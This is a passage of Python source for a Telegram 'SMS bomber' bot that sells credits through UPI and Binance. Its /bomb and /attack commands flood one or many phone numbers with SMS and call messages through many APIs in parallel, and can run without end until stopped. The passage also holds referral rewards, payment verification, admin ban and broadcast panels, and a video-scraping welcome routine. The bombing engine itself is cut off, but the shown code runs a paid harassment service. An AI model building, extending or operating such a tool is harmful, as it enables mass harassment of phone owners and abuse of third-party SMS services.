        [B("◀ ʙᴀᴄᴋ", "home:back")],
    )


def card_plans():
    rows = []
    for key, p in PLANS.items():
        rows.append([B(f"{p['name']} — ₹{p['inr']} · {p['usdt']} USDT · {p['cr']} cr", f"plan:{key}", style="primary")])
    rows.append([B("🛒 ʙᴜʏ ᴄʀᴇᴅɪᴛꜱ", "plan:menu", style="success"), B("🏠 ᴍᴇɴᴜ", "home:back")])
    body = q(
        "🛡 <b>" + t("paid access") + "</b>\n"
        "━━━━━━━━━━━━━━━\n" + "\n".join(
            f"◆ <b>{p['name']}</b> — ₹{p['inr']} · {p['usdt']} USDT · <b>{p['cr']}</b> cr"
            for p in PLANS.values()) +
        "\n━━━━━━━━━━━━━━━\n"
        f"💳 UPI: <code>{UPI_ID}</code>\n🟡 Binance UID: <code>{BINANCE_UID}</code>\n\n"
        f"✅ {t('plan chuno')} → {t('UPI ya Binance')} → {t('screenshot + TXN')}\n"
        f"💬 {t('help')}: {SUPPORT}"
    )
    return head("ᴘʟᴀɴꜱ & ᴘʀɪᴄᴇꜱ", "instant verify · upi / usdt") + body, kb(*rows)


def card_plan(key):
    p = PLANS[key]
    body = q(
        f"🛒 <b>{p['name']}</b>\n"
        f"💰 ₹{p['inr']}  |  🟡 {p['usdt']} USDT\n"
        f"⚡ <b>{p['cr']} credits</b> ({t('approx')} ₹{p['inr'] / p['cr']:.1f}/credit)\n"
        f"💡 {t('per bomb')} 1 {t('credit')} → {p['cr']} {t('bombs approx')}\n\n"
        f"{t('payment method chuno')} ↓"
    )
    return head("ᴘʟᴀɴ ᴅᴇᴛᴀɪʟ") + body, kb(
        [B(f"💸 ᴜᴘɪ — ₹{p['inr']}", f"pay:upi:{key}", style="success")],
        [B(f"🟡 ʙɪɴᴀɴᴄᴇ — {p['usdt']} ᴜꜱᴅᴛ", f"pay:bin:{key}", style="primary")],
        [B("◀ ᴘʟᴀɴꜱ", "home:plans")],
    )


def card_pay(key, method):
    p = PLANS[key]
    other = "bin" if method == "upi" else "upi"
    other_txt = f"🟡 Binance {p['usdt']} USDT" if method == "upi" else f"💸 UPI ₹{p['inr']}"
    if method == "upi":
        body = q(
            f"💸 <b>UPI PAYMENT</b>\n"
            f"💰 {t('amount')}: <b>₹{p['inr']}</b>\n"
            f"📲 UPI ID: <code>{UPI_ID}</code>\n"
            f"⚡ {t('credits')}: <b>{p['cr']}</b>  ·  🛒 {p['name']}\n\n"
            f"1️⃣ {t('amount exact bhejo')}\n2️⃣ {t('screenshot le lo')}\n3️⃣ {t('UTR / TXN id copy karo')}\n\n"
            f"⚠️ {t('bina txn verify nahi hota')}"
        )
        ref_btn = [B(f"🟡 {t('ya binance se')} — {p['usdt']} USDT", f"pay:{other}:{key}", style="primary")]
    else:
        body = q(
            f"🟡 <b>BINANCE PAYMENT</b>\n"
            f"💰 {t('amount')}: <b>{p['usdt']} USDT</b>\n"
            f"🆔 Binance UID: <code>{BINANCE_UID}</code>\n"
            f"⚡ {t('credits')}: <b>{p['cr']}</b>  ·  🛒 {p['name']}\n\n"
            f"1️⃣ {t('pay')} → {t('send')} → {t('htx / usdt network')}\n2️⃣ {t('screenshot')}\n"
            f"3️⃣ {t('TxID copy')}\n\n⚠️ {t('bina txn verify nahi hota')}"
        )
        ref_btn = [B(f"💸 {t('ya upi se')} — ₹{p['inr']}", f"pay:{other}:{key}", style="primary")]
    return head("ᴘᴀʏᴍᴇɴᴛ", f"{p['name']} · {p['cr']} credits") + body, kb(
        ref_btn,
        [B("📸 ꜱᴄʀᴇᴇɴꜱʜᴏᴛ + ᴛxɴ ʙʜᴇᴊᴏ", f"pay:send:{key}:{method}", style="success")],
        [B("🛒 ᴘʟᴀɴꜱ", "home:plans"), B("🏠 ᴍᴇɴᴜ", "home:back")],
    )


def card_invite(uid):
    me = bot.get_me().username
    link = f"https://t.me/{me}?start=ref_{uid}"
    u = get_user(uid)
    body = q(
        f"👥 <b>{t('invite karo')}</b> — +{REF_BONUS} {t('credits')}\n"
        f"{t('dost ko milega')} +{REF_JOIN_BONUS} {t('credits bonus')}\n\n"
        f"🔗 <code>{link}</code>\n\n"
        f"📊 {t('invites')}: <b>{u['refs']}</b>  ·  ⚡ {t('balance')}: {num(u['credits'])}"
    )
    return head("ɪɴᴠɪᴛᴇ") + body, kb(
        [B("📤 ꜱʜᴀʀᴇ ʟɪɴᴋ", url=f"https://t.me/share/url?url={urllib.parse.quote(link)}&text="
                                   f"{urllib.parse.quote('Join ' + BOT_NAME + ' — SMS bomber bot')}", style="success")],
        [B("◀ ʙᴀᴄᴋ", "home:back")],
    )


def card_help():
    body = q(
        "<b>" + t("kaise chalayein") + "</b>\n"
        "/bomb 9876543210 → 1 credit\n/bomb 9876543210 5 → 5 rounds\n"
        "/stop → sab band\n/active → live jobs\n\n"
        "<b>" + t("commands") + "</b>\n"
        "/start /bomb /stop /active /credits /plans /invite /help\n\n"
        f"<b>{t('credits')}</b> — {t('signup pe')} {FREE_CREDITS} free · {t('auth credit')} {BOMB_COST}/bomb\n"
        f"<b>{t('note')}</b> — {t('call/whatsapp jaisi SMS bhi jaati hai')}\n"
        f"<b>{t('support')}</b> — {SUPPORT}"
    )
    return head("ʜᴇʟᴘ") + body, kb([B("◀ ʙᴀᴄᴋ", "home:back")])


def card_active(uid):
    rows = [j for j in live_jobs() if j["uid"] == uid]
    if not rows:
        return head("ᴀᴄᴛɪᴠᴇ ᴊᴏʙꜱ") + q(t("abhi koi job nahi chh rahi")), kb(
            [B("💥 ʙᴏᴍʙ sᴛᴀʀᴛ", "home:bomb", style="success")], [B("◀ ʙᴀᴄᴋ", "home:back")])
    blocks = []
    for j in rows[:6]:
        nums = j.get("numbers") or [j["phone"]]
        rnd = j.get("rounds_done", 0)
        rlabel = "∞" if not j["rounds"] else f"{rnd}/{j['rounds']}"
        top = sorted((j.get("per") or {}).items(), key=lambda kv: -kv[1])[:3]
        lead = " · ".join(f"<code>{ph[-4:]}</code> {num(h)}" for ph, h in top)
        blocks.append(q(
            f"🎯 <code>{j['id']}</code>\n"
            f"📱 <b>{len(nums)}</b> numbers · 🔁 {rlabel} rounds\n"
            f"🔥 {num(j['hits'])} sent · ✅ {num(j['ok'])} delivered · ❌ {num(j['fail'])} fail\n"
            + (f"📊 {lead}\n" if lead else "")
            + f"⏱ {hms(int(time.time() - j['started']))} chal raha hai"))
    marks = [[B(f"🔴 ꜱᴛᴏᴘ {j['id'][-6:]}", f"jobstop:{j['id']}", style="danger")] for j in rows[:4]]
    marks.append([B("🔴 ꜱᴛᴏᴘ ᴀʟʟ", "home:stop", style="danger")])
    marks.append([B("◀ ʙᴀᴄᴋ", "home:back")])
    return head("ᴀᴄᴛɪᴠᴇ ᴊᴏʙꜱ", f"{len(rows)} running") + "\n\n".join(blocks), kb(*marks)

# ══════════════════════════════════════════════════════════════════
#  ADMIN CARDS
# ══════════════════════════════════════════════════════════════════
def stats():
    g = lambda s, a=(): (dbr(s, a, one=True) or [0])[0] or 0
    return {
        "users": g("SELECT COUNT(*) FROM users"),
        "banned": g("SELECT COUNT(*) FROM users WHERE banned=1"),
        "credits": g("SELECT SUM(credits) FROM users"),
        "hits": g("SELECT SUM(hits) FROM users"),
        "pending": g("SELECT COUNT(*) FROM orders WHERE status='pending'"),
        "approved": g("SELECT COUNT(*) FROM orders WHERE status='approved'"),
        "revenue": g("SELECT SUM(CAST(amount AS INTEGER)) FROM orders WHERE status='approved' AND method='upi'"),
    }


def card_admin():
    s = stats()
    body = q(
        f"👥 {t('users')}: <b>{num(s['users'])}</b> · 🚫 {t('banned')}: {num(s['banned'])}\n"
        f"⚡ {t('credits in market')}: <b>{num(s['credits'])}</b>\n"
        f"💥 {t('total hits')}: {num(s['hits'])}\n"
        f"⏳ {t('pending')}: <b>{num(s['pending'])}</b> · ✅ {t('approved')}: {num(s['approved'])}\n"
        f"💰 {t('upi revenue')}: ₹{num(s['revenue'])}\n"
        f"🛠 {t('maintenance')}: <b>{'ON' if maint_on() else 'OFF'}</b>"
    )
    return head("ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ", "owner / admin only") + body, kb(
        [B("➕ ᴀᴅᴅ", "adm:add", style="success"), B("➖ ᴅᴇᴅᴜᴄᴛ", "adm:deduct", style="danger")],
        [B("💸 ʀᴇꜰᴜɴᴅ", "adm:refund", style="primary"), B("🔍 ꜰɪɴᴅ", "adm:find")],
        [B("🚫 ʙᴀɴ", "adm:ban", style="danger"), B("✅ ᴜɴʙᴀɴ", "adm:unban", style="success")],
        [B(f"⏳ ᴘᴇɴᴅɪɴɢ ({s['pending']})", "adm:pending", style="primary")],
        [B("👤 ᴜꜱᴇʀꜱ", "adm:users"), B("📊 ꜱᴛᴀᴛꜱ", "adm:stats")],
        [B("📢 ʙʀᴏᴀᴅᴄᴀꜱᴛ", "adm:bcast"), B("👑 ᴀᴅᴍɪɴꜱ", "adm:admins")],
        [B("🛠 ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ: " + ("ON" if maint_on() else "OFF"), "adm:maint", style="primary")],
        [B("🏠 ᴍᴇɴᴜ", "home:back")],
    )


def card_order_admin(o):
    body = q(
        f"🧾 <b>#{o['id']}</b> · {t('new payment')}\n"
        f"👤 {name_of(o['uid'])} · <code>{o['uid']}</code>\n"
        f"🛒 {o['plan']} · {o['credits']} cr\n"
        f"💳 {o['method'].upper()} · <b>{o['amount']}</b>\n"
        f"🔑 TXN: <code>{o['txn']}</code>\n"
        f"🕒 {o['created']}"
    )
    return head("ᴠᴇʀɪꜰʏ ᴏʀᴅᴇʀ") + body, kb(
        [B("✅ ᴀᴘᴘʀᴏᴠᴇ", f"ord:ok:{o['id']}", style="success")],
        [B("❌ ʀᴇᴊᴇᴄᴛ", f"ord:no:{o['id']}", style="danger"),
         B("💸 ʀᴇꜰᴜɴᴅ", f"ord:rf:{o['id']}", style="primary")],
    )


def card_user_admin(uid):
    u = get_user(uid)
    if not u:
        return head("ᴜꜱᴇʀ") + q(t("user nahi mila")), kb([B("◀ ᴀᴅᴍɪɴ", "adm:home")])
    body = q(
        f"👤 {name_of(uid)} · <code>{uid}</code>\n"
        f"⚡ {u['credits']} cr · 💥 {u['hits']} hits · 📉 {u['spent']} spent\n"
        f"👥 {u['refs']} invites · 🆔 ref_by: {u['ref_by'] or '—'}\n"
        f"🚫 {'BANNED — ' + (u['ban_reason'] or '') if u['banned'] else 'active'}\n"
        f"🕒 {u['joined']}"
    )
    return head("ᴜꜱᴇʀ ɪɴꜰᴏ") + body, kb(
        [B("➕100", f"admq:add:{uid}:100"), B("➕50", f"admq:add:{uid}:50"),
         B("➕10", f"admq:add:{uid}:10")],
        [B("➖50", f"admq:deduct:{uid}:50"), B("➖10", f"admq:deduct:{uid}:10")],
        [B("💸 ʀᴇꜰᴜɴᴅ 50", f"admq:refund:{uid}:50")],
        [B("🚫 ʙᴀɴ", f"admq:ban:{uid}"), B("✅ ᴜɴʙᴀɴ", f"admq:unban:{uid}")],
    )

# ══════════════════════════════════════════════════════════════════
#  VIDEO (spoiler)
# ══════════════════════════════════════════════════════════════════
CAPTION = "⚡ ᴊᴇxxʏ ɴᴏɪʀ ʙᴏᴍʙᴇʀ — ʟᴀᴜɴᴄʜᴇᴅ"

_EMBED_IFRAME = re.compile(r"(?:src|url)\s*=\s*[\"'](https?://[^\"' >]+(?:embed|player)[^\"' >]*)", re.I)
_ANY_MP4 = re.compile(r"(https?://[^\"' <>]+?\.mp4(?:\?[^\"' <>]*)?)")
_OG = re.compile(r"<meta[^>]+(?:og:video(?::url|:secure_url)?|twitter:player:stream)[^>]*content=\"([^\"]+)\"", re.I)
_CONTENT_URL = re.compile(r"\"contentUrl\"\s*:\s*\"([^\"]+)\"")

UAS = (UA,
       "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122 Safari/537.36",
       "TelegramBot (like TwitterBot)")


def _get(url, ua=None, timeout=10, tries=2):
    last = None
    for i in range(tries):
        try:
            req = urllib.request.Request(url, headers={"User-Agent": ua or UA,
                                                       "Accept": "text/html,*/*"})
            return urllib.request.urlopen(req, timeout=timeout).read()
        except Exception as e:
            last = e
            print("fetch fail:", str(e)[:90], url[:60])
            time.sleep(0.5)
    return None


def _find_mp4(link):
    """t.me page -> embed iframe -> og:video -> contentUrl -> any .mp4."""
    base = link.split("?")[0]
    for ua in UAS:
        html = _get(base, ua, 10, 1)
        if not html:
            continue
        txt = html.decode("utf-8", "ignore")
        cands = []
        for rx in (_OG, _CONTENT_URL, _ANY_MP4):
            cands += [m.group(1).replace("&amp;", "&") for m in rx.finditer(txt)]
        cands += [m.group(1).replace("&amp;", "&") for m in _EMBED_IFRAME.finditer(txt)]
        for c in cands:
            if "embed" in c or "player" in c:
                sub = _get(c, ua, 8, 1)
                if not sub:
                    continue
                st = sub.decode("utf-8", "ignore")
                for rx in (_ANY_MP4, _CONTENT_URL, _OG):
                    m = rx.search(st)
                    if m:
                        cands.insert(0, m.group(1).replace("&amp;", "&"))
            elif ".mp4" in c:
                return c
        for c in cands:
            if ".mp4" in c:
                return c
        time.sleep(0.3)
    return None


def _bytes_of(url):
    for ua in UAS:
        for i in range(2):
            data = _get(url, ua, 40, 1)
            if data and len(data) > 6000:
                return data
            time.sleep(0.4)
    return None


def _send_video(cid, src, spoiler=True):
    attempts = ({'has_spoiler': True, 'supports_streaming': True},
                {'supports_streaming': True}, {})
    for try_n in range(2):
        for kw in attempts:
            try:
                return bot.send_video(cid, src, caption=CAPTION, **kw)
            except TypeError:
                continue
            except Exception as e:
                print("video try fail:", str(e)[:110])
                time.sleep(0.6)
        if isinstance(src, (str, bytes)):
            return None
        try:
            src.seek(0)
        except Exception:
            return None
    return None


def send_welcome(cid):
    """True = video chala gaya, False = skip (crash nahi)."""
    cands = []
    if WELCOME_FILE_ID:
        cands.append(lambda: _send_video(cid, WELCOME_FILE_ID))
    if WELCOME_VIDEO and os.path.exists(WELCOME_VIDEO) and os.path.isfile(WELCOME_VIDEO):
        def _local():
            with open(WELCOME_VIDEO, "rb") as fh:
                data = fh.read()
            bio = io.BytesIO(data)
            bio.name = os.path.basename(WELCOME_VIDEO) or "welcome.mp4"
            return _send_video(cid, bio) or _send_video(cid, data)
        cands.append(_local)
    if WELCOME_VIDEO and WELCOME_VIDEO.startswith("http"):
        cands.append(lambda: _send_video(cid, WELCOME_VIDEO))

        def _dl():
            mp4 = _find_mp4(WELCOME_VIDEO)
            if not mp4:
                return None
            print("mp4 mila:", mp4[:90])
            data = _bytes_of(mp4)
            if not data:
                return None
            bio = io.BytesIO(data)
            bio.name = "welcome.mp4"
            return _send_video(cid, bio) or _send_video(cid, data)
        cands.append(_dl)
    for fn in cands:
        try:
            if fn():
                return True
        except Exception as e:
            print("welcome step fail:", str(e)[:110])
    print("welcome video skip")
    return False

# ══════════════════════════════════════════════════════════════════
#  START
# ══════════════════════════════════════════════════════════════════
FRAMES = 12


def boot_quick(uid):
    """Sirf loading (maintenance screen ke liye)."""
    msg = send(uid, q("⟪ ʙᴏᴏᴛ ⟫\n[░░░░░░░░░░░░] 0%"))


def boot(uid, first=False):
    """Loading + video. Video na aaye to wahi message edit hoke function dikhata hai."""
    msg = send(uid, q("⟪ ʙᴏᴏᴛ ⟫\n[░░░░░░░░░░░░] 0%\n" + t("stack khul raha hai...")))

    def say(text, mark=None):
        if msg:
            try:
                bot.edit_message_text(text, uid, msg.message_id, reply_markup=mark,
                                      disable_web_page_preview=True)
                return
            except Exception as e:
                if "not modified" in str(e).lower():
                    return
        send(uid, text, mark)

    def step(i):
        pct = int(i / FRAMES * 100)
        label = ["ᴀᴘɪꜱ ʟᴏᴀᴅ", "ᴡᴏʀᴋᴇʀꜱ", "ᴠᴇʀɪꜰʏ", "ᴀʀᴍᴇᴅ"][min(3, i * 4 // FRAMES)]
        if msg:
            try:
                bot.edit_message_text(q(f"⟪ ʙᴏᴏᴛ ⟫\n[{bar(pct)}] {pct}%\n" + t(label + "...")),
                                      uid, msg.message_id, disable_web_page_preview=True)
            except Exception:
                pass
        else:
            return False
        time.sleep(0.2)
        return True

    for i in range(1, min(FRAMES, 6) + 1):
        if not step(i):
            break
    for i in range(7, FRAMES + 1):
        step(i)
    say(q(f"⟪ ʙᴏᴏᴛ ⟫\n[{bar(96)}] 96%\n" + t("ᴠɪᴅᴇᴏ ʟᴏᴀᴅ...")))

    ok = send_welcome(uid)
    if ok:
        say(q(f"⟪ ʙᴏᴏᴛ ⟫\n[{bar(100)}] 100%\n<b>{t('ᴀʀᴍᴇᴅ · ʟᴀᴜɴᴄʜ ʀᴇᴀᴅʏ')} 🔥</b>"))
    else:
        txt, mark = card_home(uid, first)
        say(txt, mark)
        return False
    time.sleep(0.3)
    send_home(uid, uid, first=first)
    if msg:
        try:
            bot.delete_message(uid, msg.message_id)
        except Exception:
            pass
    return ok


def home_kb():
    return kb(
        [B("💥 ʙᴏᴍʙ", "h:bomb", style="success"), B("⚡ ᴄʀᴇᴅɪᴛꜱ", "h:cr", style="primary")],
        [B("🛒 ᴘʟᴀɴꜱ", "h:plans", style="success"), B("👥 ɪɴᴠɪᴛᴇ", "h:inv", style="primary")],
        [B("⚙ ꜱᴛᴀᴛꜱ", "h:stat", style="primary"), B("ℹ ʜᴇʟᴘ", "h:help", style="primary")],
        [B("🎧 ꜱᴜᴘᴘᴏʀᴛ", f"https://t.me/{SUPPORT.lstrip('@')}", style="primary")],
    )

@bot.message_handler(commands=["start"])
def cmd_start(m):
    uid = m.from_user.id
    arg = (m.text.split(maxsplit=1) + [""])[1]
    _, new = ensure_user(uid, m.from_user.first_name, m.from_user.username)
    if is_owner(uid):
        run("INSERT OR IGNORE INTO admins(uid,added) VALUES(?,?)", (uid, NOW()))

    if new and arg.startswith("ref_"):
        try:
            ref = int(arg[4:])
        except ValueError:
            ref = 0
        ru = get_user(ref) if ref else None
        if ru and ref != uid and not dbr("SELECT 1 FROM users WHERE uid=? AND ref_by=?", (uid, ref), one=True):
            run("UPDATE users SET ref_by=?, refs=refs+1 WHERE uid=?", (ref, uid))
            add_credits(ref, REF_BONUS, "referral " + str(uid))
            add_credits(uid, REF_JOIN_BONUS, "ref join bonus")
            notify(ref, f"🎉 <b>{t('naya referral')}</b>\n👤 {name_of(uid)}\n⚡ +{REF_BONUS} {t('credits')} mil gaye!")

    if new:
        notify(uid, f"🎁 <b>{t('welcome')} {name_of(uid)}!</b>\n"
                    f"{t('aapko mila')} <b>{FREE_CREDITS} free credits</b> — {t('gift credits')}\n\n"
                    f"💥 {t('bomb')}: /bomb 9876543210")
    if maint_on() and not is_admin(uid):
        return send(uid, q("🛠 <b>" + t("maintenance mode on hai") + "</b>\n" + t("thodi der baad try karo") + f"\n💬 {SUPPORT}"))
    boot(uid, first=new)


@bot.message_handler(commands=["menu", "home"])
def cmd_menu(m):
    ensure_user(m.from_user.id, m.from_user.first_name, m.from_user.username)
    send_home(m.message.chat.id, m.from_user.id)


@bot.message_handler(commands=["help"])
def cmd_help(m):
    txt, mark = card_help()
    send(m.chat.id, txt, mark)


@bot.message_handler(commands=["credits", "balance"])
def cmd_credits(m):
    ensure_user(m.from_user.id, m.from_user.first_name, m.from_user.username)
    txt, mark = card_credits(m.from_user.id)
    send(m.chat.id, txt, mark)


@bot.message_handler(commands=["plans", "buy", "pay"])
def cmd_plans(m):
    txt, mark = card_plans()
    send(m.chat.id, txt, mark)


@bot.message_handler(commands=["invite", "ref", "referral"])
def cmd_invite(m):
    ensure_user(m.from_user.id, m.from_user.first_name, m.from_user.username)
    txt, mark = card_invite(m.from_user.id)
    send(m.chat.id, txt, mark)


@bot.message_handler(commands=["stop"])
def cmd_stop(m):
    live = [j for j in live_jobs() if j["uid"] == m.from_user.id]
    for j in live:
        j["stop"] = True
    send(m.chat.id, q(f"🔴 <b>{len(live)}</b> {t('job stop ki gayi')}") if live else q(t("koi active job nahi thi")))


@bot.message_handler(commands=["active", "status"])
def cmd_active(m):
    txt, mark = card_active(m.from_user.id)
    send(m.chat.id, txt, mark)


@bot.message_handler(commands=["bomb", "attack"])
def cmd_bomb(m):
    uid = m.from_user.id
    u, _ = ensure_user(uid, m.from_user.first_name, m.from_user.username)
    text = (m.text or "")
    parts = text.split()
    rest = " ".join(parts[1:]) if len(parts) > 1 else ""
    if not rest.strip():
        return send(m.chat.id, head("ʙᴏᴍʙ", "number bhejo") + q(
            f"📱 <b>{t('ek ya kai numbers — ek line me')}</b>\n"
            f"/bomb 9876543210\n"
            f"/bomb 9876543210 9123456788 8899001122\n"
            f"/bomb 9876543210,9123456788 5   {t('(5 rounds)')}\n\n"
            f"♾ {t('rounds na do to jab tak STOP na ho chalta rahega')}\n"
            f"⚡ {BOMB_COST} {t('credit')}/{t('round')} · {t('per number')}  \n"
            f"🔴 /stop — {t('turant band')}"), kb(
            [B("🏠 ᴍᴇɴᴜ", "home:back")]))
    if maint_on() and not is_admin(uid):
        return send(m.chat.id, q("🛠 " + t("maintenance mode on hai — thodi der baad")))
    if u["banned"]:
        return send(m.chat.id, q(f"🚫 <b>{t('aap banned ho')}</b>\n{t('reason')}: {u['ban_reason'] or '—'}"))
    tokens = [x for x in re.split(r"[\s,;/|]+", rest.strip()) if x]
    rounds = 0
    workers = 24
    pure = []
    for tok in tokens:
        d = re.sub(r"\D", "", tok)
        if len(d) <= 2 and len(tokens) > 1 and tok.isdigit():
            rounds = max(1, min(999, int(tok)))
        else:
            pure.append(tok)
    numbers, bad = parse_phones(" ".join(pure))
    if not numbers:
        return send(m.chat.id, q("❌ " + t("galat number — 10 digit chahiye") +
                                 (f"\n{', '.join(bad[:4])}" if bad else "")))
    if len(live_jobs()) >= MAX_ACTIVE_JOBS:
        return send(m.chat.id, q("⏳ " + t("server busy — thodi der baad")))
    free = is_admin(uid) or is_owner(uid)
    cost = 0 if free else (BOMB_COST if rounds == 0 else rounds * CREDITS_PER_ROUND)
    if not free and u["credits"] < (CREDITS_PER_ROUND if rounds == 0 else cost):
        return send(m.chat.id, q(f"💸 <b>{t('credits kam hain')}</b>\n"
                                 f"{t('chahiye')}: {CREDITS_PER_ROUND if rounds == 0 else cost} · {t('hai')}: {u['credits']}\n\n"
                                 f"👥 /invite → +{REF_BONUS} free\n🛒 /plans → {t('buy')}"),
                    kb([B("👥 ɪɴᴠɪᴛᴇ +6 ꜰʀᴇᴇ", "home:invite", style="success"), B("🛒 ʙᴜʏ", "home:plans")]))
    jid = new_job(uid, numbers, rounds, workers, free=free)
    mode = "∞" if rounds == 0 else str(rounds)
    txt = head("ʙᴏᴍʙ sᴛᴀʀᴛᴇᴅ", f"{len(numbers)} numbers") + q(
        f"🎯 <code>{jid}</code>\n"
        f"📱 <code>{', '.join(numbers[:6])}</code>"
        + (f" +{len(numbers) - 6} more" if len(numbers) > 6 else "") + "\n"
        f"🔁 rounds: <b>{mode}</b> {'· ∞ jab tak /stop' if rounds == 0 else ''}\n"
        f"🧩 {len(APIS)} APIs · {t('har number ko alag')}\n"
        f"⚡ {'FREE (admin)' if free else f'-{CREDITS_PER_ROUND}/round · balance: {max(0, u["credits"] - cost) if rounds else u["credits"]}'}\n"
        f"🔥 {t('live hits')}: /active  ·  🔴 /stop — {t('sab band')}")
    return send(m.chat.id, txt, kb(
        [B("📊 ʟɪᴠᴇ ꜱᴛᴀᴛᴜꜱ", "home:active", style="primary"),
         B("🔴 ꜱᴛᴏᴘ ᴀʟʟ", "home:stop", style="danger")],
        [B("🏠 ᴍᴇɴᴜ", "home:back")]))


@bot.message_handler(commands=["stop"])
def cmd_stop(m):
    live = [j for j in live_jobs() if j["uid"] == m.from_user.id]
    for j in live:
        j["stop"] = True
    send(m.chat.id, q(f"🔴 <b>{len(live)}</b> {t('job stop ki gayi')}") if live else q(t("koi active job nahi thi")),
         kb([B("🏠 ᴍᴇɴᴜ", "home:back")]))


# ══════════════════════════════════════════════════════════════════
#  CALLBACKS — HOME
# ══════════════════════════════════════════════════════════════════
@bot.callback_query_handler(func=lambda c: c.data.startswith("home:"))
def cb_home(c):
    uid = c.from_user.id
    act = c.data.split(":")[1]
    ack(c)
    if act == "bomb":
        return edit(c, head("ʙᴏᴍʙ", "number bhejo") + q(
            f"📱 <b>{t('ek ya kai numbers — ek line me')}</b>\n"
            f"/bomb 9876543210\n"
            f"/bomb 9876543210 9123456788 8899001122\n"
            f"/bomb 9876543210,9123456788 5   {t('(5 rounds)')}\n\n"
            f"♾ rounds na do to /stop tak chalta rahega\n"
            f"⚡ {BOMB_COST} cr/{t('round')}"), kb(
            [B("📱 ᴇᴋ ɴᴜᴍʙᴇʀ", "home:bomb1"), B("🔢 ᴍᴜʟᴛɪ", "home:bombm")],
            [B("🏠 ᴍᴇɴᴜ", "home:back")]))
    if act == "stop":
        live = [j for j in live_jobs() if j["uid"] == uid]
        for j in live:
            j["stop"] = True
        return edit(c, q(f"🔴 <b>{len(live)}</b> {t('job stop ki gayi')}"), kb([B("🏠 ᴍᴇɴᴜ", "home:back")]))
    if act == "active":
        txt, mark = card_active(uid)
        return edit(c, txt, mark)
    if act == "credits":
        txt, mark = card_credits(uid)
        return edit(c, txt, mark)
    if act == "plans":
        txt, mark = card_plans()
        return edit(c, txt, mark)
    if act == "invite":
        txt, mark = card_invite(uid)
        return edit(c, txt, mark)
    if act == "bomb1":
        return edit(c, head("ᴏɴᴇ ɴᴜᴍʙᴇʀ", "bhejo") + q(
            "📱 9876543210  →  /bomb 9876543210\n"
            "🔁 5 rounds: /bomb 9876543210 5"), kb([B("🏠 ᴍᴇɴᴜ", "home:back")]))
    if act == "bombm":
        return edit(c, head("ᴍᴜʟᴛɪ ɴᴜᴍʙᴇʀ", "ek line me sab") + q(
            "📱 /bomb 9876543210 9123456788 8899001122\n"
            "📱 comma/space/newline kuch bhi chalega\n"
            "⚡ har number apna round, sab parallel\n"
            "🔴 /stop → sab band"), kb([B("🏠 ᴍᴇɴᴜ", "home:back")]))
    if act == "help":
        txt, mark = card_help()
        return edit(c, txt, mark)
    if act == "back":
        txt, mark = card_home(uid)
        return edit(c, txt, mark)


@bot.callback_query_handler(func=lambda c: c.data.startswith("plan:"))
def cb_plan(c):
    ack(c)
    key = c.data.split(":")[1]
    if key == "menu":
        txt, mark = card_plans()
        return edit(c, txt, mark)
    txt, mark = card_plan(key)
    edit(c, txt, mark)


@bot.callback_query_handler(func=lambda c: c.data.startswith("pay:"))
def cb_pay(c):
    _, act, key, method = (c.data.split(":") + ["", ""])[:4]
    ack(c)
    if act == "upi" or act == "bin":
        txt, mark = card_pay(key, act)
        return edit(c, txt, mark)
    if not maint_on() or is_admin(c.from_user.id):
        pass
    ask_screenshot(c, key, method)


def ask_screenshot(c, key, method):
    p = PLANS[key]
    txt = head("ꜱᴄʀᴇᴇɴꜱʜᴏᴛ", f"{p['name']} · {p['cr']} cr") + q(
        f"📸 <b>{t('payment ka screenshot bhejo')}</b>\n"
        f"{t('ya')} /cancel\n\n"
        f"💳 {method.upper()} · {t('amount')}: <b>{'₹' + str(p['inr']) if method == 'upi' else str(p['usdt']) + ' USDT'}</b>")
    edit(c, txt, kb([B("❌ ᴄᴀɴᴄᴇʟ", "pay:cancel", style="danger")]))
    bot.register_next_step_handler(c.message, step_shot, key, method)


def step_shot(m, key, method):
    if not m or not getattr(m, "from_user", None):
        return
    uid = m.from_user.id
    if (m.text or "").startswith("/cancel"):
        send(uid, q(t("buy cancel")))
        return
    fid = None
    if m.content_type == "photo":
        fid = m.photo[-1].file_id
    elif m.document:
        fid = m.document.file_id
    if not fid:
        send(uid, q("❌ " + t("photo / screenshot bhejo")))
        bot.register_next_step_handler(m, step_shot, key, method)
        return
    bot.register_next_step_handler(m, step_txn, key, method, fid)
    send(uid, q(f"🔑 <b>{t('ab TXN id bhejo')}</b>\n"
                f"{t('upi') if method == 'upi' else t('binance')} → "
                f"{t('UTR / reference') if method == 'upi' else t('TxID / hash')}\n"
                f"<i>{t('12+ characters')}</i> · /cancel"))


def step_txn(m, key, method, fid):
    if not m or not getattr(m, "from_user", None):
        return
    uid, uname = m.from_user.id, m.from_user.username
    txn = (m.text or "").strip()
    if txn.startswith("/cancel"):
        send(uid, q(t("buy cancel")))
        return
    if len(txn) < 6:
        bot.register_next_step_handler(m, step_txn, key, method, fid)
        send(uid, q("❌ " + t("txn bahut chhota — dobara bhejo")))
        return
    p = PLANS[key]
    amount = f"₹{p['inr']}" if method == "upi" else f"{p['usdt']} USDT"
    run("INSERT INTO orders(uid,username,plan,method,amount,credits,txn,shot,created) VALUES(?,?,?,?,?,?,?,?,?)",
        (uid, uname or "", p["name"], method, amount, p["cr"], txn, fid, NOW()))
    oid = dbr("SELECT id FROM orders WHERE uid=? ORDER BY id DESC", (uid,), one=True)["id"]
    send(uid, head("ᴠᴇʀɪꜰɪᴄᴀᴛɪᴏɴ", "admin ko bhej diya") + q(
        f"🧾 #{oid} · {p['name']} · {p['cr']} cr\n💳 {method.upper()} · {amount}\n🔑 <code>{txn}</code>\n\n"
        f"⏳ {t('admin verify karega — credits turant milenge')}"), kb([B("🏠 ᴍᴇɴᴜ", "home:back")]))
    o = dbr("SELECT * FROM orders WHERE id=?", (oid,), one=True)
    txt, mark = card_order_admin(o)
    for aid in admin_ids():
        try:
            bot.send_photo(aid, fid, caption=txt, reply_markup=mark, parse_mode="HTML")
        except Exception:
            send(aid, txt, mark)


def admin_ids():
    ids = set(OWNER_IDS)
    if ADMIN_ID:
        ids.add(ADMIN_ID)
    ids |= {r["uid"] for r in dbr("SELECT uid FROM admins")}
    return ids

# ══════════════════════════════════════════════════════════════════
#  ORDERS
# ══════════════════════════════════════════════════════════════════
@bot.callback_query_handler(func=lambda c: c.data.startswith("ord:"))
def cb_order(c):
    if not is_admin(c.from_user.id):
